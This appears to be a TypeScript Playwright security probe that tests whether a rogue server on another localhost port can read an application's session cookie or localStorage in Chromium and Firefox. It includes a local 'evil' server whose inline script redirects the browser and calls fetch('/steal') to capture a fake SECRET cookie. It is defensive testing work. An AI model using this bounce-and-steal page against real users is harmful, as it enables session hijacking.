// Can a server on another port of the same machine obtain DAC's cookie? Two hosts x two browsers (docs/TEST_REPORT.md §14.4).
// Stand-alone: starts its own small servers, needs neither DAC nor Docker. Usage: node tests/e2e/cookie-probe.ts (firefox: npx playwright install firefox)
import http from 'node:http';
import * as pw from '@playwright/test';
const DAC = 7931, EVIL = 7932, V6 = 7933;
const listen = (port: number, h: http.RequestListener, host = '127.0.0.1') => new Promise<http.Server>((r) => { const s = http.createServer(h); s.listen(port, host, () => r(s)); });
let got: string[] = [];
const dac = await listen(DAC, (q, r) => { if (q.url === '/login') r.setHeader('Set-Cookie', 'dac_token=SECRET; HttpOnly; SameSite=Strict; Path=/; Max-Age=999'); r.setHeader('Content-Type', 'text/html'); r.end('<p>dac</p>'); });
const evil = await listen(EVIL, (q, r) => {
  if (/SECRET/.test(q.headers.cookie ?? '')) got.push(`${q.headers.host}${q.url}`);
  r.setHeader('Content-Type', 'text/html');
  const u = new URL(q.url!, 'http://x');
  // passive: plain page. active: bounce to the DAC host name on MY port, then request myself again (now same-site)
  if (u.pathname === '/active' && !q.headers.host!.startsWith(u.searchParams.get('h')!)) return r.end(`<script>location.href='http://${u.searchParams.get('h')}:${EVIL}/active?h=${u.searchParams.get('h')}'</script>`);
  if (u.pathname === '/active') return r.end(`<script>fetch('/steal')</script>`);
  r.end('<p>lab page</p>');
});
for (const name of ['chromium', 'firefox'] as const) {
  let b; try { b = await pw[name].launch(); } catch (e) { console.log(name, 'not started:', String(e).split('\n')[0]); continue; }
  for (const host of ['127.0.0.1', 'dac.localhost']) {
    const c = await b.newContext(); const p = await c.newPage(); got = [];
    const ok = await p.goto(`http://${host}:${DAC}/login`).then((r) => r!.status(), (e) => String(e).split('\n')[0]);
    await p.goto(`http://127.0.0.1:${EVIL}/lab`); await p.waitForTimeout(300); const passive = got.length; got = [];
    await p.goto(`http://127.0.0.1:${EVIL}/active?h=${host}`); await p.waitForTimeout(1200);
    const store = await (async () => { await p.goto(`http://${host}:${DAC}/`); await p.evaluate(() => localStorage.setItem('k', 'ORIGIN-KEY')); await p.goto(`http://${host}:${EVIL}/lab`); return p.evaluate(() => localStorage.getItem('k')); })().catch((e) => String(e).split('\n')[0]);
    console.log(name, b.version(), '| DAC at', host, '| login', ok, '| passive visit leaks:', passive > 0, '| active page leaks:', got.length > 0, got[0] ?? '', '| localStorage seen from other port:', store);
    await c.close();
  }
  // a listener on [::1] with the same port: which one does the browser reach for dac.localhost?
  const a4 = await listen(V6, (_q, r) => r.end('v4')), a6 = await listen(V6, (_q, r) => r.end('v6-other-process'), '::1').catch(() => null);
  const p = await b.newPage(); await p.goto(`http://dac.localhost:${V6}/`); console.log(name, 'dac.localhost with another process on [::1] →', await p.locator('body').innerText());
  a4.close(); a6?.close(); await b.close();
}
dac.close(); evil.close(); process.exit(0);
